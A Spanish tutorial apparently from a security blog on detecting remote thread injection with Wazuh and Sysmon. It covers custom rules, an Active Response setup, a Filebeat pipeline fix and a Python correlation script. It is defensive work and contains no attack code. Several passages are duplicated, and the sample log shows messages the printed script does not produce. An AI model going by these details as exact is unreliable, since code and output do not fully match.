- `overwrite="yes"`: Esta regla sobrescribe una regla existente con el mismo ID (si existe en las reglas por defecto de Wazuh).

Empecemos por las reglas base de Sysmon, estas reglas tienen niveles bajos (1).

**Ubicación:** `/var/ossec/ruleset/rules/local_rules.xml`

```xml
<!--
     GRUPO BASE SYSMON
-->
<group name="windows,sysmon,">

  <!-- Regla base 61600 - Activar INFO -->
  <rule id="61600" level="0" overwrite="yes">
    <if_sid>60004</if_sid>
    <field name="win.system.severityValue">^INFORMATION$</field>
    <description>Windows Sysmon informational event</description>
    <group>sysmon</group>
  </rule>

  <!-- EventID 1 - Process Create -->
  <rule id="61603" level="1" overwrite="yes">
    <if_sid>61600</if_sid>
    <field name="win.system.eventID">^1$</field>
    <description>Sysmon - Event 1: Process creation</description>
    <mitre><id>T1204</id></mitre>
    <group>sysmon_event1,process_create</group>
  </rule>

  <!-- EventID 5 - Process Terminate -->
  <rule id="61607" level="1" overwrite="yes">
    <if_sid>61600</if_sid>
    <field name="win.system.eventID">^5$</field>
    <description>Sysmon - Event 5: Process terminated</description>
    <group>sysmon_event5,process_terminated</group>
  </rule>

  <!-- EventID 8 - CreateRemoteThread -->
  <rule id="61610" level="1" overwrite="yes">
    <if_sid>61600</if_sid>
    <field name="win.system.eventID">^8$</field>
    <description>Sysmon - Event 8: CreateRemoteThread (possible process injection)</description>
    <mitre><id>T1055</id></mitre>
    <group>sysmon_event8,process_injection</group>
  </rule>

  <!-- EventID 10 - ProcessAccess -->
  <rule id="61612" level="1" overwrite="yes">
    <if_sid>61600</if_sid>
    <field name="win.system.eventID">^10$</field>
    <description>Sysmon - Event 10: Process accessed</description>
    <mitre><id>T1055</id></mitre>
    <group>sysmon_event10,process_access</group>
  </rule>

  <!-- EventID 13 - Registry modification -->
  <rule id="61615" level="1" overwrite="yes">
    <if_sid>61600</if_sid>
    <field name="win.system.eventID">^13$</field>
    <description>Sysmon - Event 13: Registry value set</description>
    <group>sysmon_event13,registry_modification</group>
  </rule>

</group>
```

La regla 61600 actúa como una capa intermedia entre la regla base de Wazuh (60004) y nuestras reglas específicas de EventID. Tiene tres funciones:

1. **Depende de 60004**: La regla 60004 es una regla base de Wazuh que detecta eventos del canal Sysmon. La 61600 se basa en ella.
2. **Filtra por severityValue**: Solo procesa eventos con `severityValue="INFORMATION"` (eventos informativos normales de Sysmon, no errores o warnings).
3. **Punto común de dependencia**: Todas las reglas de EventID (61603, 61607, 61610, etc.) dependen de 61600, evitando repetir el filtro de `severityValue` en cada una.

**Si eliminas la regla 61600:**

- Las reglas 61603, 61607, 61610, 61612, 61615 no funcionarán porque tienen `<if_sid>61600</if_sid>` y no encontrarán su regla padre.
- Podrías hacer que dependan directamente de 60004, pero tendrías que añadir el filtro `severityValue` en cada regla, lo cual es menos eficiente y más propenso a errores.

**Recomendación:** Mantén la regla 61600.

Ahora necesitamos reglas que identifiquen eventos específicos del flujo RTI y disparen el Active Response. La regla **110003** (CreateRemoteThread) actúa como **trigger principal** del script de correlación.

```xml
<!-- 
     BASE RTI FLOW (SYSMON)
 -->

<group name="windows,sysmon,custom_rti_flow">

  <!-- 1) ProcessCreate -->
  <rule id="110001" level="1">
    <if_sid>61603</if_sid>
    <description>RTI Flow: ProcessCreate</description>
    <group>rti_init_group</group>
  </rule>

  <!-- 10) ProcessAccess peligroso -->
  <rule id="110002" level="1">
    <if_sid>61612</if_sid>
    <field name="win.eventdata.GrantedAccess" type="pcre2">(?i)(0x1fffff|0x102a|0x120a|0x142a)</field>
    <description>RTI Flow: High-privilege ProcessAccess</description>
    <group>rti_access_group</group>
  </rule>

  <!-- 8) CreateRemoteThread - TRIGGER PRINCIPAL -->
  <rule id="110003" level="1">
    <if_sid>61610</if_sid>
    <description>RTI Flow: CreateRemoteThread</description>
    <group>rti_thread_group</group>
  </rule>

  <!-- 5) ProcessTerminate -->
  <rule id="110004" level="1">
    <if_sid>61607</if_sid>
    <description>RTI Flow: Process terminated</description>
    <group>rti_end_group</group>
  </rule>

</group>
```

Estas reglas también las he bajado a nivel 1 porque no queremos que generen alertas críticas individuales, solo que disparen el Active Response. La regla 110002 filtra solo los siguientes accesos (`0x1fffff`, `0x102a`, `0x120a`, `0x142a`).

Pero, aun nos queda, esto por si solo magicamente no activará ningun incidente critico con la correlación que buscamos, aqui es donde entra el modulo de active response.

**Documentación oficial:** https://documentation.wazuh.com/current/user-manual/capabilities/active-response/index.html

### Active Response Module

El módulo de Active Response de Wazuh permite ejecutar scripts o comandos automáticamente cuando se dispara una regla específica. En nuestro caso, necesitamos que cuando se detecte un EventID 8 (CreateRemoteThread) (Por ej, puede ser otro event ID), se ejecute un script Python que analice los eventos recientes y correlacione la cadena completa de RTI.

**¿Cómo funciona Active Response?**

1. **Trigger**: Cuando una regla se activa (en nuestro caso, la regla 110003), Wazuh puede ejecutar un script configurado.
2. **Ejecución**: El script se ejecuta en el servidor Wazuh (o en el agente, según la configuración) y recibe información del evento que lo disparó a través de STDIN en formato JSON.
3. **Procesamiento**: El script puede leer eventos recientes, correlacionarlos, y generar nuevas alertas o realizar acciones automáticas.

**Configuración necesaria:**

Para que Active Response funcione, necesitamos configurar tres elementos en `/var/ossec/etc/ossec.conf`:

1. **Comando**: Define el script que se ejecutará
2. **Active Response**: Vincula el comando con una regla específica
3. **Localfile**: Permite que Wazuh lea el JSON generado por el script

**Configuración en `/var/ossec/etc/ossec.conf`:**

Añade las siguientes secciones en el archivo de configuración (dentro de `<ossec_config>`):

```xml
<!-- Comando: Define el script de correlación RTI -->
<command>
  <name>rti-chain-detector</name>
  <executable>chain_rti.py</executable>
  <timeout_allowed>no</timeout_allowed>
</command>

<!-- Active Response: Ejecuta el script cuando se dispara la regla 110003 -->
<active-response>
  <disabled>no</disabled>
  <command>rti-chain-detector</command>
  <location>server</location>
  <rules_id>110003</rules_id>
</active-response>

<!-- Localfile: Lee el JSON generado por el script -->
<localfile>
  <log_format>json</log_format>
  <location>/var/ossec/logs/rti_detections.json</location>
</localfile>
```

1. **`<command>`**: Define el comando `rti-chain-detector` que ejecutará el script `chain_rti.py`. El script debe estar en `/var/ossec/active-response/bin/chain_rti.py` y ser ejecutable. `timeout_allowed="no"` significa que el script no puede ser interrumpido por timeout.

2. **`<active-response>`**: 
   - `disabled="no"`: Habilita Active Response
   - `command="rti-chain-detector"`: Nombre del comando definido anteriormente
   - `location="server"`: El script se ejecuta en el servidor Wazuh (no en el agente). Esto es importante porque el script necesita acceder a `/var/ossec/logs/alerts/alerts.json` donde están todos los eventos.
   - `rules_id="110003"`: El script se ejecutará cuando se active la regla 110003 (CreateRemoteThread)

3. **`<localfile>`**: Configura Wazuh para leer el archivo JSON que genera el script. Este archivo contiene las detecciones de cadenas RTI completas y será procesado por la regla final (100501) para generar la alerta crítica.

**Problema de alertas duplicadas:**

Uno de los problemas más frustrantes que experimenté fue que las alertas RTI aparecían **duplicadas** en el panel de alertas de Wazuh. Después de investigar, no llegué a una conclusión coherente sobre qué causaba exactamente la duplicación.

![godam.png](T1055/RTI-RWX-Win32/images/godam.png)

Realmente aún no sé qué causaba la duplicación. Sé que se arregló cuando añadí los procesadores al pipeline de filebeat (`filebeat-7.10.2-wazuh-alerts-pipeline`) para corregir los campos `agent.name` y `agent.id`, pero tampoco me quedó claro si eso lo arregló realmente o fue otra cosa. Es posible que fuera derivado de configuraciones previas que ya había tocado en Wazuh para customizar alertas. El caso es que se arregló y no quiero dar información que ni yo mismo conozco con certeza.

**Nota:** Si experimentas duplicados en tu entorno, puede ser debido a múltiples factores (múltiples instancias de Filebeat, configuración del pipeline, versiones diferentes, etc.). En mi caso, el problema se resolvió, pero no puedo asegurar exactamente qué lo causó o qué lo solucionó definitivamente.

**Configuración del Pipeline de filebeat:**

Las alertas RTI se generan en el servidor Wazuh (porque el script que veremos a continuación se ejecuta ahí), por lo que el campo `agent` por defecto apunta al servidor, no al agente donde realmente ocurrió el ataque.

![wpipe.png](T1055/RTI-RWX-Win32/images/wpipe.png)

Para solucionar esto, necesitamos modificar el pipeline de filebeat para que corrija la información del agente usando los campos `agent_name` y `agent_id` del JSON generado por el script.

**Importante:** El nombre del pipeline varía según la versión de Filebeat. En mi caso, es `filebeat-7.10.2-wazuh-alerts-pipeline` y su estructura se puede consultar con:

```bash
GET _ingest/pipeline/filebeat-7.10.2-wazuh-alerts-pipeline
```

Y desde las dev tools:

```
PUT _ingest/pipeline/filebeat-7.10.2-wazuh-alerts-pipeline

{
  "set": {
    "if": "ctx.data?.alert_type == 'RTI_CHAIN_DETECTED'",
    "field": "agent.name",
    "value": "{{data.agent_name}}",
    "override": true,
    "ignore_failure": true
  }
},
{
  "set": {
    "if": "ctx.data?.alert_type == 'RTI_CHAIN_DETECTED'",
    "field": "agent.id",
    "value": "{{data.agent_id}}",
    "override": true,
    "ignore_failure": true
  }
}
```

![wpipe2.png](T1055/RTI-RWX-Win32/images/wpipe2.png)

Esto corrige los campos `agent.name` y `agent.id` cuando detecta una alerta RTI, usando los valores del JSON generado por el script.

**Script de correlación RTI:**

Una vez en este punto, deberíamos tener el filebeat y ossec.conf "correctamente" configurados y el script de Active Response ubicado en la ruta de `/var/ossec/active-response/bin/` como mencionamos más arriba.

El script recibirá información del evento trigger a través de STDIN en formato JSON.

**Formato del JSON recibido por STDIN:**

- https://documentation.wazuh.com/current/user-manual/capabilities/active-response/custom-active-response-scripts.html

```json
{
  "version": 1,
  "origin": {
    "name": "wazuh-execd",
    "module": "active-response"
  },
  "command": "add",
  "parameters": {
    "alert": {
      "rule": {
        "id": "110003",
        "level": 1,
        "description": "RTI Flow: CreateRemoteThread"
      },
      "agent": {
        "id": "001",
        "name": "DESKTOP-U3L0927",
        "ip": "192.168.1.100"
      },
      "data": {
        "win": {
          "eventdata": {
            "sourceProcessGuid": "{88dd07be-009a-6933-ec0a-000000000900}",
            "targetProcessGuid": "{88dd07be-009a-6933-ec0a-000000000800}",
            ...
          }
        }
      }
    }
  }
}
```

El script debe leer este JSON desde STDIN, extraer la información como el `ProcessGUID` y la información del agente (`agent.name`, `agent.id`, `agent.ip`), buscar eventos relacionados en los logs recientes, y si detecta una cadena RTI completa, generar un nuevo JSON de alerta.

**Características clave del script:**

Esto corrige los campos `agent.name` y `agent.id` cuando detecta una alerta RTI, usando los valores del JSON generado por el script.

**Script de correlación:**

Una vez en este punto, deberíamos tener el filebeat y ossec.conf "correctamente" configurados y el script de Active Response ubicado en la ruta de `/var/ossec/active-response/bin/` como mencionamos más arriba.

El script recibirá información del evento trigger a través de STDIN en formato JSON.

**Formato del JSON recibido por STDIN:**

https://documentation.wazuh.com/current/user-manual/capabilities/active-response/custom-active-response-scripts.html

```json
{
  "version": 1,
  "origin": {
    "name": "wazuh-execd",
    "module": "active-response"
  },
  "command": "add",
  "parameters": {
    "alert": {
      "rule": {
        "id": "110003",
        "level": 1,
        "description": "RTI Flow: CreateRemoteThread"
      },
      "agent": {
        "id": "001",
        "name": "DESKTOP-U3L0927",
        "ip": "192.168.1.100"
      },
      "data": {
        "win": {
          "eventdata": {
            "sourceProcessGuid": "{88dd07be-009a-6933-ec0a-000000000900}",
            "targetProcessGuid": "{88dd07be-009a-6933-ec0a-000000000800}",
            ...
          }
        }
      }
    }
  }
}
```

El script debe leer este JSON desde STDIN, extraer la información como el ProcessGUID, buscar eventos relacionados en los logs recientes, y si detecta una cadena RTI completa, generar un nuevo JSON de alerta.

Pese a apoyarme en herramientas de IA (GPT & Claude), este sin duda, es el componente más complejo y el que más problemas me dio durante la implementación.

**Ubicación:** `/var/ossec/active-response/bin/chain_rti.py`

```python
#!/usr/bin/env python3

import json
import sys
import os
import fcntl
from collections import defaultdict
from datetime import datetime, timedelta

LOG_FILE = "/var/ossec/logs/active-responses.log"
ALERTS_FILE = "/var/ossec/logs/alerts/alerts.json"
DETECTIONS_FILE = "/var/ossec/logs/rti_detections.json"
LOCK_FILE = "/var/ossec/logs/rti_detector.lock"
LOOKBACK_MINUTES = 1

def log_message(msg):
    try:
        with open(LOG_FILE, "a") as f:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            f.write(f"{timestamp} - RTI_DETECTOR: {msg}\n")
    except Exception as e:
        print(f"ERROR LOGGING: {e}", file=sys.stderr)


def acquire_lock():
    try:
        lock_fd = os.open(LOCK_FILE, os.O_CREAT | os.O_WRONLY)
        fcntl.flock(lock_fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        return lock_fd
    except (IOError, OSError):
        log_message("Otra instancia ya está ejecutándose, saliendo...")
        return None


def release_lock(lock_fd):
    try:
        if lock_fd:
            fcntl.flock(lock_fd, fcntl.LOCK_UN)
            os.close(lock_fd)
            if os.path.exists(LOCK_FILE):
                os.remove(LOCK_FILE)
    except:
        pass


def parse_utc_time(utc_str):
    try:
        return datetime.strptime(utc_str, "%Y-%m-%d %H:%M:%S.%f")
    except:
        try:
            return datetime.strptime(utc_str, "%Y-%m-%d %H:%M:%S")
        except:
            return None


def read_stdin():
    try:
        input_str = sys.stdin.readline().rstrip()

        debug_file = "/tmp/rti_stdin_debug.txt"
        try:
            with open(debug_file, "w") as f:
                f.write(input_str)
        except:
            pass

        if not input_str:
            return None

        data = json.loads(input_str)
        return data

    except json.JSONDecodeError as e:
        log_message(f"Error parseando JSON: {str(e)}")
        log_message(f"JSON line: {e.lineno}, column: {e.colno}")
        log_message(f"Guardado en {debug_file}")
        return None
    except Exception as e:
        log_message(f"Error leyendo STDIN: {type(e).__name__}: {str(e)}")
        return None




def get_recent_events(lookback_minutes=5):
    events = []
    cutoff_time = datetime.now() - timedelta(minutes=lookback_minutes)

    try:
        if not os.path.exists(ALERTS_FILE):
            log_message(f"Error: {ALERTS_FILE} no encontrado")
            return events

        with open(ALERTS_FILE, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                try:
                    event = json.loads(line)
                    timestamp_str = event.get("timestamp", "")
                    if timestamp_str:
                        event_time = datetime.strptime(timestamp_str[:19], "%Y-%m-%dT%H:%M:%S")
                        if event_time >= cutoff_time:
                            events.append(event)
                except json.JSONDecodeError:
                    continue

        return events

    except Exception as e:
        log_message(f"Error leyendo alerts.json: {str(e)}")
        return []


def detect_rti_chain(events):
    process_chains = defaultdict(lambda: {"create": None, "access": None, "thread": None, "terminate": None})
    dangerous_access = ["0x1fffff", "0x102a", "0x120a", "0x142a"]

    for event in events:
        try:
            rule_id = event.get("rule", {}).get("id")
            if rule_id not in ["110001", "110002", "110003", "110004"]:
                continue

            eventdata = event.get("data", {}).get("win", {}).get("eventdata", {})
            system = event.get("data", {}).get("win", {}).get("system", {})
            event_id = system.get("eventID")
            agent_data = event.get("agent", {})

            if not event_id:
                continue

            if event_id == "1":
                guid = eventdata.get("processGuid")
                if guid:
                    process_chains[guid]["create"] = {
                        "image": eventdata.get("image"),
                        "commandLine": eventdata.get("commandLine"),
                        "parentImage": eventdata.get("parentImage"),
                        "parentCommandLine": eventdata.get("parentCommandLine"),
                        "currentDirectory": eventdata.get("currentDirectory"),
                        "user": eventdata.get("user"),
                        "integrityLevel": eventdata.get("integrityLevel"),
                        "hashes": eventdata.get("hashes"),
                        "parentProcessId": eventdata.get("parentProcessId"),
                        "utc_time": parse_utc_time(eventdata.get("utcTime")),
                        "processId": eventdata.get("processId"),
                        "agent_name": agent_data.get("name"),
                        "agent_id": agent_data.get("id"),
                        "agent_ip": agent_data.get("ip")
                    }

            elif event_id == "10":
                granted = eventdata.get("grantedAccess", "").lower()
                if any(dangerous in granted for dangerous in dangerous_access):
                    source_guid = eventdata.get("sourceProcessGUID")
                    if source_guid:
                        process_chains[source_guid]["access"] = {
                            "target_guid": eventdata.get("targetProcessGUID"),
                            "target_image": eventdata.get("targetImage"),
                            "target_processId": eventdata.get("targetProcessId"),
                            "granted_access": granted,
                            "call_trace": eventdata.get("callTrace"),
                            "source_image": eventdata.get("sourceImage"),
                            "source_processId": eventdata.get("sourceProcessId"),
                            "target_user": eventdata.get("targetUser"),
                            "utc_time": parse_utc_time(eventdata.get("utcTime"))
                        }

            elif event_id == "8":
                source_guid = eventdata.get("sourceProcessGuid")
                if source_guid:
                    process_chains[source_guid]["thread"] = {
                        "target_guid": eventdata.get("targetProcessGuid"),
                        "target_image": eventdata.get("targetImage"),
                        "target_processId": eventdata.get("targetProcessId"),
                        "new_thread_id": eventdata.get("newThreadId"),
                        "start_address": eventdata.get("startAddress"),
                        "source_image": eventdata.get("sourceImage"),
                        "source_processId": eventdata.get("sourceProcessId"),
                        "utc_time": parse_utc_time(eventdata.get("utcTime"))
                    }

            elif event_id == "5":
                guid = eventdata.get("processGuid")
                if guid:
                    process_chains[guid]["terminate"] = {
                        "image": eventdata.get("image"),
                        "utc_time": parse_utc_time(eventdata.get("utcTime")),
                        "processId": eventdata.get("processId"),
                        "user": eventdata.get("user")
                    }

        except Exception as e:
            log_message(f"Error procesando evento: {str(e)}")
            continue

    complete_chains = {}
    for guid, chain in process_chains.items():
        if all([chain["create"], chain["access"], chain["thread"], chain["terminate"]]):
            times = [chain["create"]["utc_time"], chain["access"]["utc_time"],
                     chain["thread"]["utc_time"], chain["terminate"]["utc_time"]]
            if None not in times and times == sorted(times):
                complete_chains[guid] = chain

    return complete_chains


def generate_process_tree(chain):
    parent_image = chain['create'].get('parentImage', 'N/A')
    parent_pid = chain['create'].get('parentProcessId', 'N/A')
    parent_cmd = chain['create'].get('parentCommandLine', 'N/A')
    if len(parent_cmd) > 60:
        parent_cmd = parent_cmd[:57] + "..."

    malicious_image = chain['create'].get('image', 'N/A')
    malicious_pid = chain['create'].get('processId', 'N/A')
    malicious_cmd = chain['create'].get('commandLine', 'N/A')
    if len(malicious_cmd) > 60:
        malicious_cmd = malicious_cmd[:57] + "..."

    target_image = chain['access'].get('target_image', 'N/A')
    target_pid = chain['access'].get('target_processId', 'N/A')

    tree = f"""Process Tree:
{parent_image} (PID: {parent_pid})
  └─ {parent_cmd}
     │
     ├─> {malicious_image} (PID: {malicious_pid}) [MALICIOUS]
     │   └─ {malicious_cmd}
     │      │
     │      ├─> OpenProcess({chain['access'].get('granted_access', 'N/A').upper()})
     │      │   └─> Target: {target_image} (PID: {target_pid}) [VICTIM]
     │      │
     │      ├─> VirtualAllocEx() → RWX Memory
     │      │   └─> Address: {chain['thread'].get('start_address', 'N/A')}
     │      │
     │      ├─> WriteProcessMemory()
     │      │
     │      └─> CreateRemoteThread()
     │          └─> Thread ID: {chain['thread'].get('new_thread_id', 'N/A')}
     │              └─> Code executed in: {target_image} (PID: {target_pid})
     │
     └─> Process Terminated: {chain['terminate'].get('image', 'N/A')}"""
    return tree


def generate_alert_summary(guid, chain):
    t_create = chain['create']['utc_time']
    t_terminate = chain['terminate']['utc_time']
    duration_ms = (t_terminate - t_create).total_seconds() * 1000

    hashes = chain['create'].get('hashes', '')
    sha256 = "N/A"
    if 'SHA256=' in hashes:
        sha256 = hashes.split('SHA256=')[1].split(',')[0]

    process_tree = generate_process_tree(chain)

    summary = f"""
{'='*80}
RTI CHAIN DETECTED - CRITICAL ALERT
{'='*80}
Agent: {chain['create']['agent_name']} ({chain['create']['agent_ip']})
Process GUID: {guid}

{process_tree}

Timeline ({duration_ms:.2f} ms):
  1. Process Created: {chain['create']['image']}
     PID: {chain['create']['processId']}
     User: {chain['create']['user']}
     Command: {chain['create']['commandLine']}
     Parent: {chain['create'].get('parentImage', 'N/A')} (PID: {chain['create'].get('parentProcessId', 'N/A')})

  2. Dangerous Access: {chain['access']['granted_access'].upper()}
     Target: {chain['access']['target_image']} (PID {chain['access']['target_processId']})

  3. Thread Injected: Thread ID {chain['thread']['new_thread_id']}
     Start Address: {chain['thread']['start_address']}

  4. Process Terminated: {chain['terminate']['image']}

Hash SHA256: {sha256}
MITRE ATT&CK: T1055 (Process Injection)
Severity: CRITICAL
{'='*80}
"""
    return summary


def save_detection_json(guid, chain, agent_info=None):
    try:
        existing_guids = set()
        if os.path.exists(DETECTIONS_FILE):
            try:
                with open(DETECTIONS_FILE, "r") as f:
                    for line in f:
                        try:
                            detection = json.loads(line)
                            existing_guids.add(detection.get('guid'))
                        except:
                            continue
            except Exception as e:
                log_message(f"Error leyendo detecciones existentes: {str(e)}")

        if guid in existing_guids:
            return False

        t_create = chain['create']['utc_time']
        t_terminate = chain['terminate']['utc_time']

        hashes = chain['create'].get('hashes', '')
        sha256 = "N/A"
        if 'SHA256=' in hashes:
            sha256 = hashes.split('SHA256=')[1].split(',')[0]

        if agent_info:
            agent_name = agent_info.get('name', chain['create']['agent_name'])
            agent_id = agent_info.get('id', chain['create'].get('agent_id', ''))
            agent_ip = agent_info.get('ip', chain['create']['agent_ip'])
        else:
            agent_name = chain['create']['agent_name']
            agent_id = chain['create'].get('agent_id', '')
            agent_ip = chain['create']['agent_ip']

        process_tree = generate_process_tree(chain)

        detection = {
            "alert_type": "RTI_CHAIN_DETECTED",
            "guid": guid,
            "timestamp": datetime.now().isoformat(),
            "severity": "CRITICAL",
            "agent_name": agent_name,
            "agent_id": str(agent_id),
            "agent_ip": agent_ip,
            "parent_process_image": chain['create'].get('parentImage', 'N/A'),
            "parent_process_pid": str(chain['create'].get('parentProcessId', 'N/A')),
            "parent_process_command": chain['create'].get('parentCommandLine', 'N/A'),
            "malicious_process_image": chain['create']['image'],
            "malicious_process_pid": str(chain['create']['processId']),
            "malicious_process_command": chain['create']['commandLine'],
            "malicious_process_user": chain['create']['user'],
            "malicious_process_sha256": sha256,
            "target_process_image": chain['access']['target_image'],
            "target_process_pid": str(chain['access']['target_processId']),
            "process_tree": process_tree,
            "rti_agent_name": agent_name,
            "rti_agent_id": str(agent_id),
            "rti_agent_ip": agent_ip,
            "injection_access_rights": chain['access']['granted_access'],
            "injection_thread_id": str(chain['thread']['new_thread_id']),
            "injection_start_address": chain['thread']['start_address'],
            "attack_technique": "Remote Thread Injection",
            "attack_mitre_id": "T1055",
            "attack_duration_ms": str(round((t_terminate - t_create).total_seconds() * 1000, 2))
        }

        with open(DETECTIONS_FILE, "a+") as f:
            fcntl.flock(f.fileno(), fcntl.LOCK_EX)
            try:
                f.seek(0, os.SEEK_SET)
                current_content = f.read()

                if guid in current_content:
                    for line in current_content.split('\n'):
                        if line.strip():
                            try:
                                existing_detection = json.loads(line)
                                if existing_detection.get('guid') == guid:
                                    fcntl.flock(f.fileno(), fcntl.LOCK_UN)
                                    return False
                            except:
                                continue

                f.seek(0, os.SEEK_END)
                f.write(json.dumps(detection) + "\n")
                f.flush()
            finally:
                fcntl.flock(f.fileno(), fcntl.LOCK_UN)

        return True

    except Exception as e:
        log_message(f"Error guardando JSON: {str(e)}")
        import traceback
        log_message(f"Traceback: {traceback.format_exc()}")
        return False


def main():
    lock_fd = acquire_lock()
    if not lock_fd:
        sys.exit(0)

    try:
        stdin_data = read_stdin()
        if not stdin_data:
            sys.exit(1)

        command = stdin_data.get("command", "")
        if command != "add":
            sys.exit(0)

        alert = stdin_data.get("parameters", {}).get("alert", {})
        agent_info = {
            "name": alert.get("agent", {}).get("name", ""),
            "id": alert.get("agent", {}).get("id", ""),
            "ip": alert.get("agent", {}).get("ip", "")
        }

        recent_events = get_recent_events(lookback_minutes=LOOKBACK_MINUTES)
        if not recent_events:
            sys.exit(0)

        rti_chains = detect_rti_chain(recent_events)
        if rti_chains:
            log_message(f"ALERTA: {len(rti_chains)} cadena(s) RTI detectada(s)")

            for guid, chain in rti_chains.items():
                is_new = save_detection_json(guid, chain, agent_info)
                if not is_new:
                    log_message(f"Alerta duplicada ignorada para GUID {guid}")
                    continue

                summary = generate_alert_summary(guid, chain)
                log_message(summary)


    finally:
        release_lock(lock_fd)

    sys.exit(0)


if __name__ == "__main__":
    main()
```

El script se ejecuta cuando Wazuh detecta EventID 8 (regla 110003) y realiza la correlación temporal de eventos. Su funcionamiento es el siguiente:

Lee el JSON de STDIN: La función read_stdin() lee el JSON que Wazuh envía con información del evento trigger (regla 110003).

Busca eventos recientes: La función get_recent_events() busca eventos en los últimos LOOKBACK_MINUTES (1 minuto por defecto) en /var/ossec/logs/alerts/alerts.json. Solo procesa eventos que hayan activado las reglas 110001, 110002, 110003 o 110004.

Correlaciona eventos por ProcessGUID del proceso atacante: La función detect_rti_chain() agrupa eventos por el ProcessGUID del proceso atacante:

EventID 1 (ProcessCreate): Usa processGuid del proceso creado (el atacante)

EventID 10 (ProcessAccess): Usa sourceProcessGUID del proceso que accede (el atacante)

EventID 8 (CreateRemoteThread): Usa sourceProcessGuid del proceso que inyecta (el atacante)

EventID 5 (ProcessTerminate): Usa processGuid del proceso terminado (el atacante)

4. Verifica cadena completa en orden temporal: El script verifica que existan los cuatro eventos (ProcessCreate, ProcessAccess, CreateRemoteThread, ProcessTerminate) y que ocurran en orden temporal correcto usando los timestamps UTC de cada evento.

5. Verifica duplicados y guarda la detección: Si detecta una cadena completa, la función save_detection_json() verifica que el GUID no esté ya en /var/ossec/logs/rti_detections.json. Si no es duplicado, guarda la detección en formato JSON plano.

**Prevención de duplicados:**

1. Lock de ejecución: acquire_lock() previene que múltiples instancias del script se ejecuten simultáneamente usando un archivo de lock (`/var/ossec/logs/rti_detector.lock`).

2. Verificación de GUID: save_detection_json() verifica dos veces si el GUID ya existe: 
   - **Primera verificación**: Lee el archivo completo antes de adquirir el lock para verificar si el GUID ya existe.
   - **Segunda verificación**: Con (`fcntl.flock()`), vuelve a leer el archivo y verifica el GUID antes de escribir, evitando condiciones de carrera.

El JSON generado tiene estructura plana para facilitar el procesamiento por Wazuh:

```json
{
  "alert_type": "RTI_CHAIN_DETECTED",
  "guid": "{88dd07be-009a-6933-ec0a-000000000900}",
  "timestamp": "2025-12-05T15:56:10.758",
  "severity": "CRITICAL",
  "agent_name": "DESKTOP-U3L0927",
  "agent_id": "001",
  "agent_ip": "192.168.1.100",
  "malicious_process_image": "C:\\Users\\mod\\Desktop\\RTI\\main.exe",
  "malicious_process_pid": "4528",
  "malicious_process_command": "main.exe",
  "malicious_process_user": "DESKTOP-U3L0927\\mod",
  "malicious_process_sha256": "C861990020307DC55F75867437FF6B21257800215EBC3C6564F03A70EC52050A",
  "target_process_image": "C:\\Windows\\system32\\notepad.exe",
  "target_process_pid": "1048",
  "injection_access_rights": "0x102a",
  "injection_thread_id": "4488",
  "injection_start_address": "0x000001E82FBA0000",
  "attack_technique": "Remote Thread Injection",
  "attack_mitre_id": "T1055",
  "attack_duration_ms": "48.0"
}
```

Con todo esto configurado, el flujo completo funciona así:

1. El POC ejecuta `main.exe` y genera los eventos Sysmon (EventID 1, 10, 8, 5)
2. Wazuh procesa los eventos con las reglas base (61603, 61612, 61610, 61607)
3. La regla 110003 detecta CreateRemoteThread y dispara el Active Response
4. El script `chain_rti.py` lee eventos recientes, correlaciona por ProcessGUID y detecta la cadena completa
5. Si no es duplicado, guarda la detección en `rti_detections.json` con información del agente corregida
6. Wazuh lee el JSON mediante el Localfile
7. La regla 100501 detecta `alert_type: RTI_CHAIN_DETECTED` y genera la alerta crítica
8. Filebeat indexa la alerta en Elasticsearch
9. El pipeline corrige la información del agente usando los campos `agent_name` y `agent_id` del JSON
10. Resultado: una única alerta crítica con toda la información correlacionada de la cadena RTI

**Consideraciones:**

Es importante entender que cada entorno de Wazuh es diferente. Las configuraciones que funcionaron en mi caso pueden no funcionar en otros entornos por varias razones:

- El script busca eventos en los últimos 1 minuto por defecto. Si los eventos están muy separados temporalmente, la correlación puede fallar. Ajustar LOOKBACK_MINUTES.

- Si tienes problemas, revisa los logs de Active Response en /var/ossec/logs/active-responses.log y los logs de Filebeat para identificar errores de procesamiento.

```bash
sudo tail -f /var/ossec/logs/active-responses.log | grep --color=always -A 50 "RTI_DETECTOR"

-- Ejecuta el poc en la maquina victima y al poco tiempo verás lo siguiente:

2025-12-11 20:23:44 - RTI_DETECTOR: RTI Chain Detector finalizado
2025-12-11 20:23:44 - RTI_DETECTOR: ================================================================================
2025-12-11 21:11:37 - RTI_DETECTOR: ================================================================================
2025-12-11 21:11:37 - RTI_DETECTOR: RTI Chain Detector iniciado (Active Response)
2025-12-11 21:11:37 - RTI_DETECTOR: STDIN length: 3914 chars
2025-12-11 21:11:37 - RTI_DETECTOR: STDIN preview: {"version":1,"origin":{"name":"node01","module":"wazuh-execd"},"command":"add","parameters":{"extra_args":[],"alert":{"timestamp":"2025-12-11T21:11:37.567+0000","rule":{"level":1,"description":"RTI Fl...
2025-12-11 21:11:37 - RTI_DETECTOR: JSON parseado OK - command: add
2025-12-11 21:11:37 - RTI_DETECTOR: Trigger: Rule 110003 desde agente RTISandbox
2025-12-11 21:11:37 - RTI_DETECTOR: Agente desde STDIN: RTISandbox (ID: 004, IP: 10.0.2.15)
2025-12-11 21:11:37 - RTI_DETECTOR: Proceso trigger GUID: {88dd07be-3386-693b-3502-000000000c00}
2025-12-11 21:11:38 - RTI_DETECTOR: Eventos recientes leídos: 102 (últimos 1 minutos)
2025-12-11 21:11:38 - RTI_DETECTOR: ⚠️ ALERTA: 1 cadena(s) RTI detectada(s) ⚠️
2025-12-11 21:11:38 - RTI_DETECTOR: Detección guardada en /var/ossec/logs/rti_detections.json para GUID {88dd07be-3386-693b-3502-000000000c00}
2025-12-11 21:11:38 - RTI_DETECTOR:
================================================================================
RTI CHAIN DETECTED - CRITICAL ALERT
================================================================================
Agent: RTISandbox (10.0.2.15)
Process GUID: {88dd07be-3386-693b-3502-000000000c00}

Process Tree:
C:\\Windows\\System32\\cmd.exe (PID: 7360)
  └─ \"C:\\Windows\\System32\\cmd.exe\"
     │
     ├─> C:\\Users\\mod\\Desktop\\RTI\\main.exe (PID: 5068) [MALICIOUS]
     │   └─ main.exe
     │      │
     │      ├─> OpenProcess(0X102A)
     │      │   └─> Target: C:\\Windows\\system32\\notepad.exe (PID: 1408) [VICTIM]
     │      │
